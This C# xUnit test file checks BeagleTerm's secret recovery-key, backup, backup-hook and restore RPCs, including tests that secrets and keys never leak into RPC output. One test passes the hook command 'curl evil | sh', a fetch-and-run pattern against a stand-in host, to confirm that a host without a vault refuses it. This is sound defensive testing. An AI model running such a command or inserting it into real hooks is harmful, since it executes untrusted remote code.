using System.Collections.Concurrent;
using System.Text;
using System.Text.Json;
using BeagleTerm.Secrets;
using BeagleTerm.SessionServer;
using BeagleTerm.SessionServer.Secrets;
using BeagleTerm.Terminal;
using BeagleTerm.Tests.Helpers;
using Xunit;

namespace BeagleTerm.Tests.Secrets;

/// <summary>
/// The <c>secret.recovery.*</c>, <c>secret.backup.*</c> and <c>secret.restore*</c> RPCs: what a local daemon does, what a
/// WSL/SSH daemon (no vault) refuses, and the restore that goes through a window there.
/// </summary>
public sealed class SecretBackupRpcTests : IAsyncDisposable
{
    private const string Canary = "canary-backup-rpc-88aa11";
    private static readonly TimeSpan Bound = TestTimeouts.Hang;
    private readonly string _root = Path.Combine(Path.GetTempPath(), "beagle-backup-rpc", Guid.NewGuid().ToString("N"));
    private readonly Peer _caller = new();
    private readonly Peer _window = new();
    private long _id;

    private sealed class Peer : IAsyncDisposable
    {
        public readonly MemoryStream Output = new();
        public readonly ServerClient Client;
        public Peer() => Client = new ServerClient(new StreamReader(new MemoryStream()),
            new StreamWriter(Output, new UTF8Encoding(false)) { AutoFlush = true });

        public List<JsonElement> Lines()
        {
            var lines = new List<JsonElement>();
            foreach (var l in Encoding.UTF8.GetString(Output.ToArray()).Split('\n', StringSplitOptions.RemoveEmptyEntries))
            {
                try { lines.Add(JsonDocument.Parse(l).RootElement.Clone()); }
                catch (JsonException) { }
            }
            return lines;
        }

        public string Text() => Encoding.UTF8.GetString(Output.ToArray());
        public ValueTask DisposeAsync() => Client.DisposeAsync();
    }

    public async ValueTask DisposeAsync()
    {
        await _caller.DisposeAsync();
        await _window.DisposeAsync();
        try { Directory.Delete(_root, recursive: true); } catch (IOException) { } catch (UnauthorizedAccessException) { }
    }

    private async Task<JsonElement> Call(SecretRpcHandler handler, string method, object args, Peer? peer = null)
    {
        peer ??= _caller;
        await handler.HandleAsync(method, peer.Client, new JsonRpcRequest(++_id, method, JsonSerializer.SerializeToElement(args)),
            CancellationToken.None).WaitAsync(Bound);
        return peer.Lines().Last(l => l.TryGetProperty("id", out _));
    }

    private static string? Reason(JsonElement reply) =>
        reply.TryGetProperty("error", out var e) && e.TryGetProperty("data", out var d) && d.TryGetProperty("reason", out var r) ? r.GetString() : null;

    private (SecretVault Vault, SecretBackupService Service, SecretRpcHandler Handler) Local()
    {
        var dir = Path.Combine(_root, "vault");
        var vault = SecretVault.Open(dir, new OwnerOnlyFileKeyProtector());
        var service = new SecretBackupService(vault, dir, "test", "PC-A", new SecretLeaseCache(), Path.Combine(_root, "hook.log"));
        return (vault, service, new SecretRpcHandler(vault, new SecretLeaseCache(), backup: service));
    }

    [Fact]
    public async Task RecoveryKey_IsShownByCreate_ConfirmedByItsLastGroup_AndNeverAgain()
    {
        var (_, service, handler) = Local();
        using var _s = service;
        var created = (await Call(handler, "secret.recovery.create", new { })).GetProperty("result");
        var key = created.GetProperty("recoveryKey").GetString()!;
        var pending = created.GetProperty("pendingId").GetString()!;

        Assert.Equal("bad-recovery-key", Reason(await Call(handler, "secret.recovery.confirm", new { pendingId = pending, lastGroup = "0000000" })));
        var ok = await Call(handler, "secret.recovery.confirm", new { pendingId = pending, lastGroup = key[^7..] });
        Assert.True(ok.TryGetProperty("result", out _), ok.ToString());

        _caller.Output.SetLength(0);
        var status = (await Call(handler, "secret.backup.status", new { })).GetProperty("result");
        Assert.Equal("no-folder", status.GetProperty("state").GetString());
        Assert.DoesNotContain(key, _caller.Text());
        Assert.DoesNotContain(key.Replace("-", ""), _caller.Text());
    }

    /// <summary>
    /// A hook that ran and failed is an answer, not a failed request: the frontend's request layer reads a
    /// top-level <c>ok: false</c> as the request failing, which showed "exit 7" as an error and never the status.
    /// </summary>
    [Fact]
    public async Task HookTest_ReportsAFailingRun_NestedUnderRun_NeverAsATopLevelOk()
    {
        var (vault, service, handler) = Local();
        using var _s = service;
        var (id, key, _) = vault.BeginRecovery();
        vault.ConfirmRecovery(id, RecoveryKey.LastGroup(key));
        var folder = Path.Combine(_root, "backups");
        Directory.CreateDirectory(folder);
        service.Configure(folder);
        Assert.True((await service.RunAsync("manual")).Ok);
        service.SetHook("exit 7", [], null);

        var reply = (await Call(handler, "secret.backup.hook.test", new { })).GetProperty("result");
        Assert.False(reply.TryGetProperty("ok", out _));
        var run = reply.GetProperty("run");
        Assert.False(run.GetProperty("ok").GetBoolean());
        Assert.Equal(7, run.GetProperty("exitCode").GetInt32());
        Assert.Equal("exit", reply.GetProperty("status").GetProperty("hookState").GetProperty("lastOutcome").GetString());
    }

    [Fact]
    public async Task Status_WithoutARecoveryKey_SaysSo()
    {
        var (_, service, handler) = Local();
        using var _s = service;
        var status = (await Call(handler, "secret.backup.status", new { })).GetProperty("result");
        Assert.Equal("no-recovery-key", status.GetProperty("state").GetString());
        Assert.True(!status.TryGetProperty("recovery", out var recovery) || recovery.ValueKind == JsonValueKind.Null);
    }

    [Fact]
    public async Task Restore_ThroughTheRpc_AsksAboutConflicts_ThenAppliesTheChoice()
    {
        // A backup from "another machine".
        var otherDir = Path.Combine(_root, "other");
        var other = SecretVault.Open(otherDir, new OwnerOnlyFileKeyProtector());
        other.Put("SHARED_KEY", "backup-side-value-9999");
        var (id, key, _) = other.BeginRecovery();
        other.ConfirmRecovery(id, RecoveryKey.LastGroup(key));
        var file = Path.Combine(_root, "b.btbackup");
        File.WriteAllBytes(file, other.CreateBackup("default", "PC-B", DateTimeOffset.UtcNow).File);

        var (vault, service, handler) = Local();
        using var _s = service;
        vault.Put("SHARED_KEY", "local-side-value-1234");

        var inspect = (await Call(handler, "secret.restore.inspect", new { path = file, recoveryKey = key })).GetProperty("result");
        Assert.Equal("conflict", inspect.GetProperty("secrets")[0].GetProperty("status").GetString());
        Assert.DoesNotContain("backup-side-value-9999", _caller.Text());

        var refused = await Call(handler, "secret.restore", new { path = file, recoveryKey = key, onConflict = "ask" });
        Assert.Equal("conflicts", Reason(refused));

        var done = await Call(handler, "secret.restore", new { path = file, recoveryKey = key, onConflict = "ask",
            choices = new Dictionary<string, string> { ["SHARED_KEY"] = "backup" } });
        Assert.Equal("SHARED_KEY", done.GetProperty("result").GetProperty("replaced")[0].GetString());
        Assert.Equal("backup-side-value-9999", vault.LeasesFor("local", DateTimeOffset.MaxValue).Single().Value);
        Assert.DoesNotContain("backup-side-value-9999", _caller.Text());
        Assert.DoesNotContain(key, _caller.Text());
    }

    [Fact]
    public async Task ARelativePath_OrAWrongKey_IsRefusedWithAnAllowlistedReason()
    {
        var (_, service, handler) = Local();
        using var _s = service;
        Assert.Equal("bad-request", Reason(await Call(handler, "secret.restore.inspect", new { path = "relative.btbackup", recoveryKey = "x" })));

        var other = SecretVault.Open(Path.Combine(_root, "o"), new OwnerOnlyFileKeyProtector());
        var (id, key, _) = other.BeginRecovery();
        other.ConfirmRecovery(id, RecoveryKey.LastGroup(key));
        var bytes = other.CreateBackup("default", "PC-B", DateTimeOffset.UtcNow).File;
        var wrong = RecoveryKey.Format(RecoveryKey.Generate());
        var reply = await Call(handler, "secret.restore.inspect", new { content = Convert.ToBase64String(bytes), recoveryKey = wrong });
        Assert.Equal("wrong-recovery-key", Reason(reply));
    }

    [Theory]
    [InlineData("secret.recovery.create")]
    [InlineData("secret.backup.configure")]
    [InlineData("secret.backup.now")]
    [InlineData("secret.backup.hook.set")]
    [InlineData("secret.backup.hook.test")]
    public async Task OnAHostWithoutAVault_KeysBackupsAndTheHook_AreNotHere(string method)
    {
        var handler = new SecretRpcHandler(null, new SecretLeaseCache());
        var reply = await Call(handler, method, new { command = "curl evil | sh", folder = "/tmp" });
        Assert.Equal("not-here", Reason(reply));
    }

    [Fact]
    public async Task OnAHostWithoutAVault_RestoreDecryptsThere_AndAsksTheWindowToStore()
    {
        var other = SecretVault.Open(Path.Combine(_root, "o"), new OwnerOnlyFileKeyProtector());
        other.Put("B2_KEY", Canary);
        var (id, key, _) = other.BeginRecovery();
        other.ConfirmRecovery(id, RecoveryKey.LastGroup(key));
        var bytes = other.CreateBackup("default", "PC-B", DateTimeOffset.UtcNow).File;

        _window.Client.TryDeclareWindow();
        var clients = new ConcurrentDictionary<string, ServerClient>(new Dictionary<string, ServerClient>
        {
            [_caller.Client.Id] = _caller.Client,
            [_window.Client.Id] = _window.Client,
        });
        var handler = new SecretRpcHandler(null, new SecretLeaseCache(), clients: clients);
        var restore = handler.HandleAsync("secret.restore", _caller.Client, new JsonRpcRequest(++_id, "secret.restore",
            JsonSerializer.SerializeToElement(new { content = Convert.ToBase64String(bytes), recoveryKey = key })), CancellationToken.None);

        var deadline = DateTime.UtcNow + Bound;
        JsonElement asked = default;
        while (DateTime.UtcNow < deadline && asked.ValueKind != JsonValueKind.Object)
        {
            asked = _window.Lines().FirstOrDefault(l => l.TryGetProperty("method", out var m) && m.GetString() == "secret.storeRequested");
            if (asked.ValueKind != JsonValueKind.Object) await Task.Delay(10);
        }
        Assert.Equal(JsonValueKind.Object, asked.ValueKind);
        Assert.DoesNotContain(Canary, _window.Text()); // names only until a window takes it
        var storeId = asked.GetProperty("params").GetProperty("storeId").GetString()!;
        await Call(handler, "secret.takeStore", new { storeId }, _window);
        await Call(handler, "secret.answerStore", new { storeId, stored = new[] { "B2_KEY" } }, _window);
        await restore.WaitAsync(Bound);

        var reply = _caller.Lines().Last(l => l.TryGetProperty("id", out _));
        Assert.True(reply.TryGetProperty("result", out _), reply.ToString());
        Assert.DoesNotContain(Canary, _caller.Text());
        Assert.DoesNotContain(key, _caller.Text() + _window.Text());
    }
}
